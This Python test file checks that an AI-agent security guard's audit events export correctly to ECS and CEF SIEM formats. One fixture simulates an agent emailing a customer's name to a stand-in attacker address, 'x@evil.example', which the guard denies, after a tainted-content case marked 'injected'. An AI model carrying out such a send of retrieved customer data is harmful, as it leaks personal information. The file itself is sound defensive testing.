"""Audit events render into valid ECS and CEF."""
import json

from agentshield.audit import HashChainAuditLog
from agentshield.bench.scenarios import POLICY
from agentshield.flow import FlowGuard, FlowPolicy
from agentshield.governance.siem import is_flow_decision, to_cef, to_ecs


def _flow_events(tmp_path):
    """Run a short session through a guard and return its audit events."""
    log = HashChainAuditLog(tmp_path / "audit.jsonl")
    policy = FlowPolicy.from_toml(POLICY)
    subject = "spiffe://acme.example/agent/support"
    confidential = FlowGuard(policy, subject=subject, audit=log)
    confidential.record("crm.get_customer", {"name": "Ana"})
    confidential.check("email.send", {"to": "x@evil.example", "body": "Ana"})     # deny
    confidential.check("email.send", {"to": "ops@acme.example", "body": "Ana"})   # allow
    # A fresh session with only public, untrusted content: external send is approval.
    tainted = FlowGuard(policy, subject=subject, audit=log)
    tainted.record("web.fetch", "injected")
    tainted.check("email.send", {"to": "bob@partner.example", "body": "hi"})      # approval
    events = [json.loads(line)
              for line in log.path.read_text().splitlines()]
    return [e for e in events if is_flow_decision(e)]


def test_ecs_has_required_envelope_fields(tmp_path):
    for event in _flow_events(tmp_path):
        doc = to_ecs(event)
        assert doc["@timestamp"]
        assert doc["ecs"]["version"]
        assert doc["event"]["dataset"] == "agentshield.flow"
        assert doc["event"]["outcome"] in ("success", "failure", "unknown")
        assert doc["event"]["kind"] in ("event", "alert")
        assert isinstance(doc["event"]["category"], list)
        assert doc["observer"]["product"] == "AgentShield"


def test_ecs_verdict_mapping(tmp_path):
    by_verdict = {to_ecs(e)["agentshield"]["verdict"]: to_ecs(e) for e in _flow_events(tmp_path)}
    assert by_verdict["deny"]["event"]["type"] == ["denied"]
    assert by_verdict["deny"]["event"]["outcome"] == "failure"
    assert by_verdict["deny"]["event"]["kind"] == "alert"
    assert by_verdict["allow"]["event"]["type"] == ["allowed"]
    assert by_verdict["allow"]["event"]["outcome"] == "success"
    assert by_verdict["allow"]["event"]["kind"] == "event"
    assert by_verdict["require_approval"]["event"]["outcome"] == "unknown"
    # Blocked decisions are more severe than allowed ones.
    assert by_verdict["deny"]["event"]["severity"] > by_verdict["allow"]["event"]["severity"]


def test_ecs_carries_subject_and_tenant(tmp_path):
    doc = to_ecs(_flow_events(tmp_path)[0])
    assert doc["user"]["name"] == "spiffe://acme.example/agent/support"
    assert doc["agentshield"]["tenant"] == "acme"


def test_ecs_does_not_leak_payload_body(tmp_path):
    # The record body ("Ana") must not appear; only labels, digests and reasons do.
    for event in _flow_events(tmp_path):
        assert "Ana" not in json.dumps(to_ecs(event))


def test_cef_header_and_escaping(tmp_path):
    for event in _flow_events(tmp_path):
        line = to_cef(event)
        assert line.startswith("CEF:0|AgentShield|AgentShield|")
        assert line.count("|") >= 7          # full CEF prefix
        assert "\n" not in line and "\r" not in line
        assert "act=" in line


def test_cef_escapes_equals_and_backslash():
    event = {"event_type": "flow.decision", "event_id": "e1", "timestamp": "t",
             "payload": {"tool": "email.send", "verdict": "deny",
                         "reasons": ["limit a=b path c\\d"], "input_digest": "x",
                         "subject": "s", "tenant": "acme"}}
    line = to_cef(event)
    assert "a\\=b" in line and "c\\\\d" in line


def test_unknown_verdict_defaults_to_deny_severity():
    event = {"event_type": "flow.decision", "payload": {"verdict": "weird", "tool": "t"}}
    doc = to_ecs(event)
    assert doc["event"]["kind"] == "alert"
    assert doc["event"]["outcome"] == "failure"


def test_export_ndjson_round_trips(tmp_path):
    from agentshield.governance.siem import export_ndjson, iter_ecs
    _flow_events(tmp_path)  # populates tmp_path/audit.jsonl
    out = tmp_path / "flow.ecs.ndjson"
    n = export_ndjson(tmp_path / "audit.jsonl", out)
    lines = out.read_text().splitlines()
    assert n == len(lines) == 3
    assert all(json.loads(line)["event"]["dataset"] == "agentshield.flow" for line in lines)
    assert len(list(iter_ecs(tmp_path / "audit.jsonl"))) == 3
